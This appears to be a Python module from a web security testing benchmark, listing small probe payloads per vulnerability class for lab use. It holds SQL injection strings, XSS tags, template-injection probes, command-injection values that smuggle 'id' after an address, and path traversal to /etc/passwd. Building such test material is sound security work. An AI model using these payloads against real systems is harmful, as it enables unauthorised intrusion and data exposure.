"""Small, harmless probe payloads for WebSecBench (lab only).

Phase P4 turns this into a retrieval-augmented payload library.
"""
from __future__ import annotations

PAYLOADS: dict[str, list[str]] = {
    "sqli": ["' OR '1'='1' -- ", "' OR 1=1 -- "],
    "reflected_xss": ["<script>alert(1)</script>", "<b>WSB_MARKER</b>"],
    "stored_xss": ["<img src=x onerror=alert(1)>"],
    "ssti": ["{{7*7}}", "{{config}}"],
    "command_injection": ["127.0.0.1; id", "127.0.0.1 & echo WSB_CMD"],
    "path_traversal": ["../secret.txt", "../../etc/passwd"],
    "open_redirect": ["https://example.com/"],
}
